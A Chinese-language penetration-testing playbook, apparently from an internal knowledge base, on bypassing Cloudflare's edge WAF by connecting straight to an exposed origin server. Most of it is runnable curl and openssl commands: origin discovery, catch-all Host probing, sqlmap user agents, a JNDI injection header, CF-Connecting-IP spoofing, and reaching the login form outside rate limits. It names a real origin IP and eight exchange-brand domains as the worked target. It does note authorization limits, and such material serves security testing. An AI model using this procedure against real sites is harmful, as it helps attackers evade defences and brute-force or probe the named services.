# Cloudflare 源站直连绕过边缘 WAF（无回源白名单 + catch-all vhost + 三族差分 + 负向校准）

## 前提
- 目标域名由 Cloudflare 前置，但源站 IP 公网可达（无回源 IP 白名单）。
- 零凭据；只读 GET 即可定性。
- 全程 `curl --noproxy '*'`；`--resolve <域名>:443:<源站IP>` 可在保留 SNI/Host 的同时钉住源站。

## 步骤与判据

### 1) 定位并确权源站（最容易出错的一步）
```
# 证书反查：FOFA cert="<域名>" / crt.sh + 子域解析比对，取非 CDN 段主机
openssl s_client -connect <ORIGIN_IP>:443 -servername <域名> </dev/null \
  | openssl x509 -noout -subject -issuer -ext subjectAltName
```
判据：
- `subject=CN=<域名>`、SAN 为该域名（本例单域），`issuer=Let's Encrypt`；
- 与边缘证书（通常 `*.<域名>` 通配）**不是同一张**。
⇒ 证书自证该 IP 承载该域业务。

> 重要：不要套用「必须看到 Cloudflare Origin CA 才算源站」的模板。使用 Let's Encrypt/商业单域证书的源站同样成立，套用 Origin CA 判据会直接产出假阴性（见 kb#27811 的适用范围）。

### 2) 确认无回源白名单
```
curl -sS --noproxy '*' -D - -o body.html --resolve "<域名>:443:<ORIGIN_IP>" "https://<域名>/"
```
判据：`200` + 完整业务页（本例 31313B 登录页）；响应头为 **nginx 原生**（`Server: nginx/1.22.1`），**无 `cf-ray` / `cf-cache-status`**；`Set-Cookie` 为应用自身会话（本例 `advanced-site` / `language` / `_csrf-site`）。
⇒ 任意公网来源均可直连源站。

### 2b) catch-all vhost 判定：任意 Host 头直出同一业务站（不需要先知道真实域名）
直接用 IP + 任意/随机 Host 发请求，看是否仍是同一份业务体：

```bash
# ① 已知域名 + 一批候选/友商域名 + 一个保证不存在的随机域名做对照
for d in "$DOMAIN" change-x.net pridechange.org t-exchange.org 100btc.net \
         101crypta.site sbitcoin.site 24xbtc.info server1.pfmap.com \
         "no-such-$(date +%s).invalid"; do
  curl -sS --noproxy '*' -k -H "Host: $d" "https://<ORIGIN_IP>/" \
    -o "v_$d.html" -w "Host=$d HTTP=%{http_code} SIZE=%{size_download}\n"
done

# ② 比对页面指纹（title / csrf-param / 静态资源哈希）
grep -ho '<title>[^<]*</title>' v_*.html | sort -u
```

判据：
- **全部 `200`，SIZE 差在 ±10B 内，`<title>` 完全一致** ⇒ nginx 只有一个默认 server 块即业务站，`server_name` 无白名单、无 444/421 拒绝；
- **随机 `.invalid` 域名也是 200 同一站** ⇒ catch-all 成立，不是"碰巧命中了某个别名"；
- 成立即可把该 IP 直接当**该站源站**写进资产，无需证书反查兜底（但证书反查仍建议做，用于排除"同 IP 多站合租"的误判）。

反向用法（资产归因）：对归属不明的 IP，灌一批候选域名，凡返回同一 title / 同一 CSRF 参数 / 同一静态资源指纹的，即同机部署（或迁移遗留），可用于关联同一运营方、识别"专属源站"与"合租 IP/共享主机"。
本例同一 IP 上 change-x.net / pridechange.org / t-exchange.org / 100btc.net / 101crypta.site / sbitcoin.site / 24xbtc.info / server1.pfmap.com 全部命中同一站 ⇒ 单台源站同时承载多个换汇品牌，攻破点即多品牌共同暴露。

反例（判定不成立）：
- 随机 Host 返回 `400 / 421 / 444`、默认欢迎页、或证书告警页 ⇒ 存在 Host 白名单或独立默认站，必须回到证书/SAN/FOFA 反查确权；
- 各 Host 返回不同 title ⇒ 同 IP 多站（合租），catch-all 不成立，不能据此把整台机器认定为单一目标源站。

### 2c) TLS 与端口层面的补充判据
```bash
# 不带 SNI 也应返回目标域证书（说明 443 默认证书即业务证书）
openssl s_client -connect <ORIGIN_IP>:443 </dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName
# 80 端口：通常由源站自己 301 到 https（这一步同样不经 CF）
curl -sS --noproxy '*' -I "http://<ORIGIN_IP>/" 
```
注意：证书按**实测输出**判定，不要预设"必须与边缘同证书"或"必须与边缘不同"——本例实测为 Let's Encrypt 单域 `CN=<域名>`、SAN 仅该域，既非 CF 通配、也非 Origin CA，仍完全成立。

### 3) 三族边缘规则差分（同一请求，边缘 vs 源站各一发）
| 规则族 | 触发方式 | 边缘期望 | 源站期望 |
|---|---|---|---|
| UA 黑名单 | `-A 'sqlmap/1.7'`（另测 Nikto/Havij/ZmEu/libwww-perl/Java） | `403` / 17B / `error code: 1010` | `200` / 完整业务页 |
| JNDI 头 | `-H 'X-Api-Version: ${jndi:ldap://127.0.0.1/a}'` | `403` / 4556B | `200` |
| CF-Connecting-IP 伪造 | `-H 'CF-Connecting-IP: 127.0.0.1'` | `403` / 17B / `error code: 1000` | `200` |

判据：每族都要 **3/3 稳定**（同一 UA/头重复三次都成立），且源站侧返回的业务体与正常请求 md5 相同。
⇒ 边缘 WAF/反自动化/反伪造层在源站入口完全不存在。

### 4) 负向校准（本条最容易误判的地方，务必做）
把「应用层自己返回的 403」与「边缘 403」区分开：
```
for p in /gii /debug /admin; do
  curl -sS --noproxy '*' -o /dev/null -w "$p edge=%{http_code} %{size_download}\n" "https://<域名>$p"
  curl -sS --noproxy '*' -o /dev/null -w "$p origin=%{http_code} %{size_download}\n" --resolve "<域名>:443:<ORIGIN_IP>" "https://<域名>$p"
done
# 再对源站侧逐个头伪造：XFF / X-Real-IP / Client-IP / Forwarded / True-Client-IP / CF-Pseudo-IPv4
```
判据（应用层 403 的三个特征）：
1. 响应头为 nginx **原生**（不是 CF 的 `error code` 页）；
2. 403 与 404 使用**同一套错误页模板**、体积一致（本例 27273B）；
3. 伪造任何来源 IP 头后**仍然 403**（服务端按真实对端 IP 判定 `allowedIPs`）。
⇒ `/gii`、`/debug` 属 Yii2 框架 `allowedIPs` 自封，**不是**边缘规则，不得计入「绕过成果」。

### 5) 认证面直连验证（绕过 CF 后的实际收益点）
```
curl -sS --noproxy '*' -k --resolve "<域名>:443:<ORIGIN_IP>" "https://<域名>/login" -o login.html -w "HTTP=%{http_code} SIZE=%{size_download}\n"
grep -o '<title>[^<]*</title>' login.html
```
判据：`200` + 登录页完整表单（本例 31313B，`<title>Логин</title>`，含 `LoginForm[login]` / `LoginForm[password]`）。
⇒ 登录/注册/下单等认证与业务接口全部位于 WAF 之外，后续的凭据验证、暴力尝试、自动化请求都不会被 Bot 管理/速率限制拦截（**但仍须遵守授权约束：≤50 次/入口、≤5 分钟，禁止字典与 DoS**）。

### 6) 顺带完成的其它判定（同一轮里做掉）
- 端口普查（串行建连，避免 nmap 并发漏报）：本例 22/80/443 开放；3306 开放但按源 IP 拒绝；其余关闭/过滤。
- 是否存在查询参数级校验：两侧各打一组含特殊字符的 query，若回包一致 ⇒ 无参数校验。
- 是否有限速：40 并发 GET，两侧均无限速响应。

## 影响
- 边缘的 UA 黑名单、JNDI/Log4Shell 类头规则、来源伪造防护、速率限制与访问日志全部可被一次性跳过。
- 扫描器与缺陷验证工具（sqlmap/Nikto 等）在源站侧不再被识别，等价于「无 WAF 的内网式直连」。
- catch-all vhost 意味着源站无法靠 Host 白名单做隐蔽：任何指向该 IP 的域名（含废弃域名、被抢注域名、钓鱼域名）都能直出业务站，既扩大攻击面，也可能被用于仿冒/域名接管场景。
- 同 IP 承载多个品牌时，单点失守即多品牌同时暴露（本例 8 个换汇相关域名共用 159.198.79.36）。
- 与「限速桶按 XFF 分桶」或明文源站组合时，暴露面进一步放大。

## 常见失败原因
1. **出口被 Cloudflare 侧拦截**：基线请先确认 `https://<域名>/` 走边缘能 200；若边缘本身封了你的出口，换出口再测。
2. **DNS 仍指向 CF**：必须用 `--resolve` 或直接对 IP 发 `Host:`，否则测的还是边缘。
3. **把应用 403 当边缘 403**：见步骤 4 的三条特征，必须逐条核对。
4. **只测一族规则**：不同 zone 的规则集差异很大，至少覆盖 UA / 已知验证头 / CF 专属头三类。
5. **套用「必须 Origin CA 证书」的旧模板**：Let's Encrypt 单域证书的源站会被误判为「不是源站」。
6. **只发真实域名的 Host 就下结论**：会误以为"源站只认这个域名"。必须加一个随机 `.invalid` 域名做对照，才能区分 catch-all 与单 vhost。
7. **只在 80 上判 catch-all**：80 可能只做 301（301 本身也可能被 catch-all 掩盖），最终判据要在 443 上取业务体 SIZE / title。
8. **把 catch-all 当成"这些域名属于同一运营方"**：catch-all 只证明服务端不区分 Host。要断言同源运营，还需 DNS/WHOIS/证书历史/页面指纹等旁证。
9. **HTTP CONNECT 代理探测异常**：部分代理不转发 server-first 流量或改写 SNI，HTTP 类证据一律走直连出口复测。

## 关联
- 通用模板（要求 Cloudflare Origin CA 证书，适用于另一类部署）：kb#27811。
- TLS 证书 CN 反查不走 CDN 子域的方法：kb#94。
- FOFA 证书反查 + Host 头直连 + 逐标签 diff 的实例：kb#27754。
- CF 边缘按 IP 地理位置做围栏、源站直连绕过：kb#881。
- 同一目标 22/3306 直连暴露面与认证面取证：kb#28248。